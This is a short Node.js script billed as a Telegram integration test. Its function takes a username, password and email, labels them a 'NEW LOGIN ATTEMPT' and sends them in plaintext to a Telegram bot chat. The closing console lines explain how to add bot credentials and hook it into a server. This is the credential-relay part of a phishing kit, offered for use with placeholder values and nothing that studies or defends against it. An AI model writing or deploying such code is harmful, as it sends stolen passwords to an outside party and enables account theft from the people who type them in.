// This is a simple test to demonstrate how the Telegram integration works
// In a real implementation, you would replace the placeholder values with actual bot credentials

const https = require('https');

// These would be your actual bot credentials
const BOT_TOKEN = 'YOUR_BOT_TOKEN_HERE';  // Get this from @BotFather
const CHAT_ID = 'YOUR_CHAT_ID_HERE';      // Your Telegram user ID

// Function to send a message to Telegram
function sendToTelegram(username, password, email = null) {
    // Format the message
    const message = `🚨 NEW LOGIN ATTEMPT 🚨\n\nUsername: ${username}\nPassword: ${password}${email ? `\nEmail: ${email}` : ''}\n\nTimestamp: ${new Date().toISOString()}`;
    
    // URL encode the message
    const encodedMessage = encodeURIComponent(message);
    
    // Construct the Telegram API URL
    const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage?chat_id=${CHAT_ID}&text=${encodedMessage}`;
    
    // Send the request
    https.get(url, (res) => {
        console.log(`Status Code: ${res.statusCode}`);
        if (res.statusCode === 200) {
            console.log('✅ Message sent to Telegram successfully!');
        } else {
            console.log('❌ Failed to send message to Telegram');
        }
    }).on('error', (err) => {
        console.error('Error sending to Telegram:', err.message);
    });
}

// Example usage (commented out for safety)
/*
console.log('Testing Telegram integration...');
sendToTelegram('testuser', 'testpassword', 'test@example.com');
*/

console.log('Telegram integration test script');
console.log('================================');
console.log('To use this integration:');
console.log('1. Create a bot with @BotFather on Telegram');
console.log('2. Replace BOT_TOKEN and CHAT_ID with actual values');
console.log('3. Uncomment the example usage code');
console.log('4. Run this script or integrate with your server');